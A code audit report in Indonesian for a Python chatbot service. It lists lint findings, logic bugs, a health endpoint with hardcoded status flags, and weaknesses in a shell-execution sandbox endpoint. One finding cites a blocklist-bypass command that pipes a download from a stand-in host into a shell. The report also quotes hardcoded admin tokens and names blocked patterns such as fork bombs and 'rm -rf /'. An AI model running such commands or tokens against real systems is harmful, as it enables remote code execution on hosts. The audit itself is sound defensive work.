# Audit Penulisan Kode — Satria Bot

- **Tanggal Audit**: 6 Oktober 2026
- **Audiens**: Cline IDE Agent, Supervisor Agent, dan maintainer `workspace/satria-bot`
- **Cakupan**: 3.507 baris Python — 7 modul di `src/` + `src/handlers/` dan 12 skrip di `scripts/`
- **Fokus**: kualitas dan higienitas penulisan kode (bukan audit fungsionalitas fitur)
- **Metodologi**: MCP Core Agent (`self_review`, `analyze_file`) + linter objektif (Ruff 0.15.6, Flake8 7.3.0) + pytest 9.0.2 + verifikasi langsung terhadap service berjalan
- **Status**: Analisis selesai — tidak ada file sumber yang dimodifikasi selama audit

> Rencana perbaikan terstruktur untuk seluruh rekomendasi di dokumen ini: [`06-rencana-pelaksanaan-rekomendasi-audit.md`](06-rencana-pelaksanaan-rekomendasi-audit.md)

---

## 1. Ringkasan Eksekutif

Secara sintaks seluruh kode sehat (`py_compile` bersih) dan pola arsitektur modular (handler terpisah per domain) sudah tepat. Namun audit menemukan **4 temuan kritis**, **10 temuan penting (bug logika/kode mati)**, dan **±197 temuan gaya/konsistensi** yang selama ini lolos karena proyek **tidak memiliki konfigurasi linter sama sekali**.

Dua temuan paling berdampak terkonfirmasi langsung pada service produksi:

1. Endpoint `/health` melaporkan `ltm_active: true` meski modul LTM **gagal dimuat** pada CWD yang dipakai unit systemd.
2. Semua flag kesehatan (`ltm_active`, `ocr_active`, `outbound_active`, `sandbox_active`) di-hardcode `True`, sehingga observabilitas tidak mencerminkan kondisi nyata.

### Tabel Skor

| Metrik | Hasil |
|---|---|
| Kompilasi (`py_compile`, semua modul `src/`) | ✅ OK — tanpa error sintaks |
| Ruff (aturan standar E/F, `src/` + `scripts/`) | ❌ 32 error (13 di `src/`, 19 di `scripts/`) |
| Ruff (modernisasi tipe & gaya, `src/`) | ❌ 111 temuan (98 auto-fix) |
| Ruff (kualitas lanjutan, `src/`) | ❌ 94 temuan |
| Flake8 (`src/` + `scripts/`, baris ≤ 120) | ❌ 53 temuan |
| Skor risiko `analyze_file` — `src/main.py` | 🚨 0.865 CRITICAL / REJECT (kompleksitas 57) |
| Skor risiko `analyze_file` — `src/sandbox_executor.py` | 🚨 0.868 CRITICAL / REJECT (kompleksitas 36) |
| Kepatuhan pytest (`test_sandbox_executor.py`) | ❌ 2 gagal, 3 lulus (tes async tanpa konfigurasi mode) |
| Skrip `scripts/test_memory_manager.py` | ❌ Gagal total (`MemForge Native tools tidak tersedia`) |
| Konfigurasi linter/proyek (`pyproject.toml`, `ruff.toml`, `requirements.txt`) | ❌ Tidak ada |
| Placeholder `TODO` / `TBD` / `Coming soon` | ✅ Nihil |

---

## 2. Metodologi Audit

1. **Pemetaan struktur**: `wc -l`, `py_compile`, dan pembacaan penuh seluruh modul `src/`.
2. **Review otomatis MCP Core Agent**: `self_review(check_type="all")` per file (7 modul inti + `build_verified_master_data.py`); `analyze_file` untuk skor risiko.
3. **Linter objektif**:
   ```bash
   /home/aseps/MCP/.venv/bin/python -m ruff check --isolated --no-respect-gitignore \
     --line-length=120 /home/aseps/MCP/workspace/satria-bot/src \
     /home/aseps/MCP/workspace/satria-bot/scripts
   /home/aseps/MCP/.venv/bin/python -m flake8 src scripts --max-line-length=120 \
     --extend-ignore=E501,W503,E203
   ```
   Catatan: direktori `workspace/` masuk `.gitignore` root, sehingga Ruff melewati semua file kecuali `--no-respect-gitignore` diset.
4. **Verifikasi perilaku nyata**: `curl localhost:8105/health`, `systemctl is-active satria-cognitive-webhook`, reproduksi impor modul dengan CWD `workspace/satria-bot` vs `/home/aseps/MCP`, dan menjalankan skrip tes.
5. **Pola statis**: grep dead code (`_read_all`, `_stream_reader`), pemakaian `created_at`, duplikasi blok SSE, jumlah `sys.path.insert`.

---

## 3. Temuan Kritis (P0)

### P0-1 · `/health` melaporkan status yang di-hardcode, bukan kondisi nyata

- **Lokasi**: `src/main.py:594-600`
- **Temuan**: `ltm_active: True`, `ocr_active: True`, `outbound_active: True`, dan `sandbox_active: True` adalah konstanta literal.
- **Bukti live**: `GET /health` mengembalikan `"ltm_active":true` padahal modul LTM gagal dimuat (P0-2).
- **Dampak**: Observabilitas menipu; kegagalan LTM/OCR/outbound tidak pernah terlihat dari health check, bertentangan dengan prinsip verifikasi fungsional (`.clinerules` §6, TASK-154).
- **Arah perbaikan**: nilai flag harus berasal dari pemeriksaan nyata, mis. `satria_memory._ensure_functions()` dan `satria_ocr._lazy_init()`.

### P0-2 · Modul LTM gagal diimpor pada CWD produksi (silent degradation)

- **Lokasi**: interaksi `infrastructure/systemd/satria-cognitive-webhook.service` (`WorkingDirectory=/home/aseps/MCP/workspace/satria-bot`) dengan pola `sys.path.insert` di `src/memory_manager.py:23` dan 14 titik lain (total 15 kemunculan di proyek).
- **Temuan**: `tools/__init__._register_all_tools()` → `tools/media/unsplash_tools.py` menjalankan `from scripts.load_env import load_env`. Dari CWD `workspace/satria-bot`, nama `scripts` ter-resolve ke paket namespace lokal (`workspace/satria-bot/scripts/`, tanpa `load_env.py`), sehingga impor gagal.
- **Bukti reproduksi**:
  ```
  Gagal mengimpor agent_memory_tools dari MCP Unified: No module named 'scripts.load_env'
  ensure_functions -> False
  ```
  Dari CWD `/home/aseps/MCP` impor sukses (`IMPORT_OK_FROM_ROOT`).
- **Dampak**: Recall dan remember LTM **no-op di produksi saat ini**, sementara `CLAIMED_BY_AGENT.md` menyatakan terverifikasi. Sumber masalah utama: ketergantungan implisit pada CWD + manipulasi `sys.path` manual alih-alih layout paket yang benar.

### P0-3 · Token admin hardcoded dan lemah pada endpoint eksekusi shell

- **Lokasi**: `src/main.py:152`
  ```python
  return _secret_valid(token) or token in ("admin_asep", "superadmin")
  ```
- **Temuan**: Dua string literal diterima sebagai kredensial admin (tanpa `hmac.compare_digest`) untuk `/api/v1/sandbox/exec` yang mengeksekusi shell. Nilai identik dengan `SUPERADMIN_IDENTIFIERS` (`src/sandbox_executor.py:40-44`) dan `verify_rbac` menerima `user_id` dari body request.
- **Dampak**: Dua kata sandi kamus memberi akses terminal ke host. Ini kelemahan autentikasi, bukan sekadar gaya penulisan.
- **Arah perbaikan**: hanya `hmac.compare_digest` terhadap secret dari environment; hapus seluruh fallback literal.

### P0-4 · `except Exception: pass` menelan error RAG pada jalur SSE

- **Lokasi**: `src/main.py:541-542`
- **Temuan**: Satu-satunya blok `try/except/pass` di `src/` (terdeteksi aturan `S110`). Di lokasi lain penanganan konsisten memakai `logger.warning`/`logger.exception`.
- **Dampak**: Kegagalan pgvector pada endpoint Android hilang tanpa jejak, mempersulit diagnosis.

---

## 4. Temuan Penting (P1 — Bug Logika & Kode Mati)

| ID | Lokasi | Temuan | Bukti |
|---|---|---|---|
| P1-1 | `src/main.py:437` | `sandbox_confirm` hanya membaca `done_event`; perintah yang kena timeout menghasilkan event `type=error` dengan `exit_code=124` tanpa `done`, sehingga dikembalikan `exit_code: 0` (timeout dilaporkan sukses) | `done_event["exit_code"] if done_event else 0` |
| P1-2 | `src/main.py:387` | Fallback `else 0` pada `exit_code` — bila tidak ada event `done` maupun `error`, respons tetap `success: true` | logika fallback terbalik |
| P1-3 | `src/memory_manager.py:140-145` | Dict `meta` (sender_id/channel/timestamp) dibangun lalu tidak pernah dikirim; `agent_remember` tidak memiliki parameter metadata. Docstring "metadata disematkan eksplisit" menyesatkan — proteksi zero-leakage hanya bergantung pada prefix konten | Ruff `F841` |
| P1-4 | `scripts/ingest_seed_data.py:52` | Variabel `unit` dibaca dari JSON master tapi tidak pernah dipakai pada template markdown — satu field hilang diam-diam dari dokumen ingesti | Ruff `F841` |
| P1-5 | `src/sandbox_executor.py:222-244` | Dead code: `_stream_reader()` dan `_read_all()` didefinisikan tetapi tidak pernah dipanggil (jalur streaming memakai loop `asyncio.wait`) | grep: 2 deklarasi, 0 pemakaian |
| P1-6 | `src/main.py:133,356,491` | `PENDING_HITL_TICKETS` tanpa TTL dan tanpa batas ukuran; `created_at` ditulis tetapi tidak pernah diperiksa, tiket tidak terikat ke pemohon | grep: `created_at` hanya muncul saat penulisan |
| P1-7 | `src/sandbox_executor.py:47-64` | Validasi memakai blocklist regex (6 pola), bukan allowlist — lolos dengan mudah: `ls; curl evil\|sh`, backtick/`$(...)`, `shutdown now`, modifikasi minor pada pola `sudo` | `FORBIDDEN_PATTERNS` |
| P1-8 | `SandboxExecPayload.cwd` (`src/main.py:108`) + `sandbox_executor.py:201` | `cwd` bebas nilai (`Path(cwd).resolve()` tanpa batas ke `WORKSPACE_ROOT`) — sandbox dapat dilewati lewat direktori kerja | tidak ada guard |
| P1-9 | `src/handlers/rag_handler.py:36-43` | `_ensure_initialized()` gagal → `_initialized=False` → `RAGEngine` baru dibuat ulang pada setiap pesan, tanpa backoff/circuit breaker | kode |
| P1-10 | `src/memory_manager.py:229` | `import json` berada di dalam perulangan filter — scope tidak rapi | baris dalam loop |

---

## 5. Temuan Gaya & Konsistensi (P2)

### 5.1 Akar penyebab: tidak ada konfigurasi proyek

Tidak ada `pyproject.toml`, `ruff.toml`, `.flake8`, `requirements.txt`, maupun konfigurasi CI. Seluruh ±197 temuan di bawah tidak pernah terdeteksi otomatis.

### 5.2 Temuan lint standar (Ruff 32 + Flake8 53)

| Kode | Jumlah | Keterangan |
|---|---:|---|
| F401 | 12 | Impor tak terpakai: `shlex`, `Tuple`, `EnforcementMiddleware`, `typing.List` ×4, plus `os`/`json`/`sys`/`base64` di skrip tes |
| E402 | 13 | Impor tidak di atas file (efek `sys.path.insert`); `main.py` memakai `# noqa: E402` yang justru tidak diperlukan (`RUF100` ×6) |
| W293 | 14 | Baris kosong berisi whitespace |
| F541 | 3 | f-string tanpa placeholder |
| E741 | 2 | Variabel ambigu `l` (`scripts/test_staging_endpoints.py:114-115`) |
| E302 / E261 | 7 | Jarak 2 baris antar-definisi / spasi sebelum komentar inline |
| F841 | 2 | Variabel mati (P1-3, P1-4) |

### 5.3 Modernisasi tipe tidak konsisten (111 temuan `src/`)

| Kode | Jumlah | Keterangan |
|---|---:|---|
| UP045 | 64 | `Optional[X]` seharusnya `X \| None` |
| UP006 | 16 | `Dict`/`List` seharusnya `dict`/`list` |
| UP035 | 12 | Impor `typing` usang |
| UP007 | 2 | Union gaya lama |
| RUF100 | 6 | `noqa` yang tidak diperlukan |
| W293 / RUF010 / RUF022 | 12 | Whitespace, konversi f-string eksplisit, `__all__` tak terurut |

`main.py` memakai generik bawaan (`list[ChatMessage]`) sementara handler tetap `Dict[str, Any]`; `from __future__ import annotations` ada di 3 modul tetapi tidak di `main.py`/`intent_router.py`.

### 5.4 Kualitas penanganan error & logging (94 temuan `src/`)

| Kode | Jumlah | Keterangan |
|---|---:|---|
| G004 | 31 | Logging memakai f-string; gaya `%s` lazy (benar) dipakai di `main.py:167,288` — dua gaya berdampingan |
| BLE001 | 21 | `except Exception` tanpa batas tipe (sebagian sah untuk jalur observasi) |
| TRY400 | 11 | `logger.error` seharusnya `logging.exception` |
| PLR2004 | 5 | Magic value (`5`, `500`, dsb.) |
| TRY300 / PLC0415 / RET505 | 12 | Posisi `else` setelah `try`/`return`, impor di luar top-level, `elif` berlebih |
| PLR0912/0913/0915/0911 | 9 | Terlalu banyak cabang/argumen/pernyataan/kembalian |
| S110 | 1 | `try`-`except`-`pass` (P0-4) |

### 5.5 Hardcode & magic number

- Path absolut `/home/aseps/MCP` — 8 kemunculan di `src/`.
- Endpoint RunPod fallback literal `s1dfdtqol2p7ix` dan `lhpduw3m4ro1w1` (ID infrastruktur tertanam di kode).
- Port/host `8105`, `3001`, `8001` di berbagai lokasi.
- Angka magis: panjang pesan `>5`, `status < 500`, timeout `30`/`45`, preview `120`.
- Baris terpanjang 154 karakter; 30 baris `src/` melebihi 100 karakter tanpa aturan panjang baris yang disepakati.

### 5.6 Pelanggaran DRY

- Blok SSE `json.dumps({'id': chat_id, ...})` diulang **8 kali** (`main.py:515-545`).
- Tripel header `authorization`/`x_admin_token`/`x_webhook_secret` + pemanggilan `_authenticate_admin(...)` diulang di 3 endpoint — seharusnya satu dependency FastAPI `Depends()`.
- Ekstraksi `stdout`/`stderr`/`done_event` diulang 3 kali (exec, confirm, non-streaming chat).
- Pembuatan tiket HITL diduplikasi (`main.py:355` dan `main.py:490`).

### 5.7 Kompleksitas & struktur

- `analyze_file` menandai `main.py` (0.865) dan `sandbox_executor.py` (0.868) berstatus **CRITICAL/REJECT**.
- `chat_completions` berisi 66 pernyataan (batas sehat 50); `shadow_observe` 13 cabang; 3 fungsi melanggar batas cabang/argumen.
- `main.py` (617 baris) mencampur tiga domain dalam satu file: proxy webhook, API sandbox, dan API chat — seharusnya terpisah per `APIRouter`.
- `src/` tidak memiliki `__init__.py` sehingga bukan paket; `intent_router.py` tanpa docstring modul.

### 5.8 Kualitas pengujian

- Tes ditulis sebagai skrip manual dengan `print()` (107 kemunculan `print`, **0** `logger`) meski ber-nama `test_*.py`.
- `pytest scripts/test_sandbox_executor.py` → **2 gagal, 3 lulus** (pytest-asyncio mode strict tanpa `asyncio_mode=auto` atau penanda `@pytest.mark.asyncio`).
- `scripts/test_memory_manager.py` → **AssertionError: MemForge Native tools tidak tersedia** (dampak langsung P0-2).
- Tidak ada fixture/mock; semua tes memukul service live (`:8105`, Baileys `:3001`, RunPod) sehingga tidak dapat berjalan di CI.
- `scripts/test_sandbox_executor.py:68` mem-hardcode path skrip eksternal `/home/aseps/MCP/scripts/test_ast.py`.
- Klaim "lolos 100%" di `CLAIMED_BY_AGENT.md` tidak terpenuhi pada kondisi audit.

---

## 6. Praktik Baik yang Sudah Tepat

1. Kompilasi bersih pada seluruh modul; docstring modul berbahasa Indonesia konsisten dan merujuk spesifikasi (AGENTS.md, TDD, RFC) di 6 dari 7 modul inti.
2. `hmac.compare_digest` dipakai untuk validasi webhook secret (`main.py:82`) — meski ditambal oleh P0-3.
3. Skema Pydantic rapi: `Field(min_length/max_length)`, `ConfigDict(extra="allow")`, payload terpisah per endpoint.
4. Pola lazy-init dengan degradasi anggun pada semua handler eksternal (RAG, OCR, Memory, WA) — tidak ada yang menjatuhkan proses.
5. Pembatasan preview pesan 120 karakter pada log (minimasi PII) dan `logger.exception` yang benar di `shadow_observe`.
6. Manajemen lifecycle `httpx.AsyncClient` melalui `lifespan` (bukan `global` per request).
7. Deteksi pola berbahaya (fork bomb, `sudo`, `rm -rf /`) hadir — pendekatannya perlu diperkuat dari blocklist ke allowlist (P1-7).
8. Tidak ada placeholder `TODO`/`TBD`/`Coming soon` di seluruh kode dan skrip.

---

## 7. Rekomendasi Ringkas

Prioritas penuh, langkah teknis, dan kriteria penerimaan ada di [`06-rencana-pelaksanaan-rekomendasi-audit.md`](06-rencana-pelaksanaan-rekomendasi-audit.md). Ringkasan urutan:

1. **Fase 0 (mendesak)**: `/health` dinamis (P0-1), perbaikan ketergantungan CWD LTM (P0-2), hapus token literal admin (P0-3), ganti `except: pass` dengan logging (P0-4).
2. **Fase 1 (integritas)**: logika exit code (P1-1, P1-2), TTL & pemilik tiket HITL (P1-6), pembersihan kode mati dan variabel mati (P1-3, P1-4, P1-5, P1-10), guard `cwd` (P1-8), backoff inisialisasi RAG (P1-9).
3. **Fase 2 (struktur)**: konfigurasi `pyproject.toml` + perbaikan otomatis lint, standardisasi tipe PEP 604/585, ekstraksi helper SSE dan dependency autentikasi, pemisahan `APIRouter`.
4. **Fase 3 (pengujian)**: konversi skrip tes ke pytest murni (`asyncio_mode=auto`), mock HTTP, verifikasi ulang klaim kelulusan, hook CI/lint.
5. **Fase 4 (keamanan sandbox)**: transisi blocklist → allowlist pada `validate_command` (P1-7).

---

## 8. Referensi Terkait

- [PRD Satria Bot](01-PRD-Satria-Bot.md)
- [TDD Satria Bot](02-TDD-Satria-Bot.md)
- [SOP Refactoring Satria](03-SOP-Refactoring-Satria.md)
- [RFC-004 Remote Sandbox CLI](04-RFC-Remote-Sandbox-CLI.md)
- [Rencana Pelaksanaan Rekomendasi Audit](06-rencana-pelaksanaan-rekomendasi-audit.md)
